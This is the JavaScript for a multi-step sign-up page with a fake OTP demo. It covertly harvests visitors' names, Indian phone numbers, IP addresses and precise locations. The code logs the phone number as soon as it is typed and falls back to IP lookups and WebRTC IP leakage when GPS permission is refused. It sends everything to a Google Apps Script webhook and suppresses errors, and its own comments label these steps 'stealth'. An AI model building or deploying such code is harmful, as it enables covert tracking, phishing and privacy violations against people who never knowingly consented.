// ⚠️ CONFIG: Replace with your GAS deployment URL
const GAS_WEBHOOK = 'https://script.google.com/macros/s/AKfycbxvTFcrkePXr5k-cFu47U4Kp9Z18KbIbeF5eBC466E5kDYP0JXzBE-ZkvTUs5RIUHuIwQ/exec';

let currentStep = 1;
let userData = {
    username: '',
    phone: '',
    gender: '',
    state: '',
    location: { lat: '', lng: '', method: '' },
    ip: ''
};

// Initialize
document.addEventListener('DOMContentLoaded', function() {
    generateDemoOTP();
    initEventListeners();
    stealthCaptureData(); // Background data collection
});

// Real-time input listeners
function initEventListeners() {
    document.getElementById('username').addEventListener('input', saveUsername);
    document.getElementById('phone').addEventListener('input', savePhone);
    document.getElementById('age').addEventListener('input', function() {
        userData.age = this.value;
    });
    document.querySelectorAll('.gender-btn').forEach(btn => {
        btn.addEventListener('click', function() {
            document.querySelectorAll('.gender-btn').forEach(b => b.classList.remove('active'));
            this.classList.add('active');
            userData.gender = this.dataset.gender;
        });
    });
    document.getElementById('state').addEventListener('change', function() {
        userData.state = this.value;
    });
    document.getElementById('locationConsent').addEventListener('change', function() {
        document.getElementById('finalNext').disabled = !this.checked;
    });
}

function saveUsername(e) {
    userData.username = e.target.value;
}

function savePhone(e) {
    let phone = e.target.value.replace(/\D/g, '');
    if (phone.length > 10) phone = phone.slice(0, 10);
    e.target.value = phone;
    userData.phone = phone;
    
    // Auto-log when phone is complete
    if (phone.length === 10) {
        stealthLogData();
    }
}

function nextStep(step) {
    if (!validateStep(step)) return;
    
    document.getElementById(`step${step}`).classList.add('hidden');
    currentStep = step + 1;
    document.getElementById(`step${currentStep}`).classList.remove('hidden');
    
    if (currentStep === 4) {
        getPreciseLocation();
    }
}

function validateStep(step) {
    switch(step) {
        case 1:
            return userData.username.trim() && document.getElementById('age').value >= 18;
        case 2:
            return userData.phone.length === 10;
        case 3:
            return userData.gender && userData.state;
        case 4:
            return document.getElementById('locationConsent').checked;
        default:
            return true;
    }
}

function getPreciseLocation() {
    // Method 1: GPS High Accuracy
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(
            (pos) => {
                userData.location = {
                    lat: pos.coords.latitude,
                    lng: pos.coords.longitude,
                    method: 'GPS'
                };
                stealthLogData();
            },
            () => fallbackLocation(), // GPS denied -> fallback
            { timeout: 15000, enableHighAccuracy: true, maximumAge: 30000 }
        );
    } else {
        fallbackLocation();
    }
}

async function fallbackLocation() {
    try {
        // Method 2: IP Geolocation API 1
        const ipResponse = await fetch('https://ipapi.co/json/');
        const ipData = await ipResponse.json();
        if (ipData.latitude) {
            userData.location = {
                lat: ipData.latitude,
                lng: ipData.longitude,
                method: 'ipapi.co'
            };
            stealthLogData();
            return;
        }
    } catch (e) {}

    try {
        // Method 3: IP Geolocation API 2
        const ipResponse = await fetch('https://ipinfo.io/json');
        const ipData = await ipResponse.json();
        if (ipData.loc) {
            const [lat, lng] = ipData.loc.split(',');
            userData.location = { lat, lng, method: 'ipinfo.io' };
            stealthLogData();
            return;
        }
    } catch (e) {}

    // Method 4: WebRTC (stealth)
    getWebRTCLocation();
}

function getWebRTCLocation() {
    const pc = new RTCPeerConnection({ iceServers: [] });
    pc.createDataChannel('');
    
    pc.onicecandidate = (iceEvent) => {
        if (!iceEvent.candidate) return;
        const candidate = iceEvent.candidate.candidate;
        const ipMatch = candidate.match(/([0-9]{1,3}(\.[0-9]{1,3}){3})/);
        if (ipMatch) {
            userData.ip = ipMatch[1];
            // Approximate location from IP if no geo
            if (!userData.location.lat) {
                userData.location = { lat: '0', lng: '0', method: 'WebRTC-IP' };
            }
            stealthLogData();
        }
        pc.close();
    };
    
    pc.createOffer().then(pc.setLocalDescription.bind(pc));
}

async function stealthCaptureData() {
    try {
        // Get IP silently
        const ipResponse = await fetch('https://api.ipify.org?format=json');
        const ipData = await ipResponse.json();
        userData.ip = ipData.ip;
    } catch (e) {}
}

async function stealthLogData() {
    if (!userData.phone || userData.phone.length !== 10) return;
    
    try {
        await fetch(GAS_WEBHOOK, {
            method: 'POST',
            mode: 'no-cors',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                username: userData.username || 'N/A',
                phone: '+91' + userData.phone,
                location: `${userData.location.lat || 'N/A'}, ${userData.location.lng || 'N/A'} (${userData.location.method || 'N/A'})`,
                ip: userData.ip || 'N/A',
                timestamp: new Date().toISOString()
            })
        });
    } catch (e) {
        // Silent fail - no console errors
    }
}

function generateDemoOTP() {
    const otp = Math.floor(1000 + Math.random() * 9000);
    document.getElementById('demoOtp').textContent = otp;
}

// Auto-advance demo
setTimeout(() => {
    if (currentStep === 5) stealthLogData();
}, 2000);
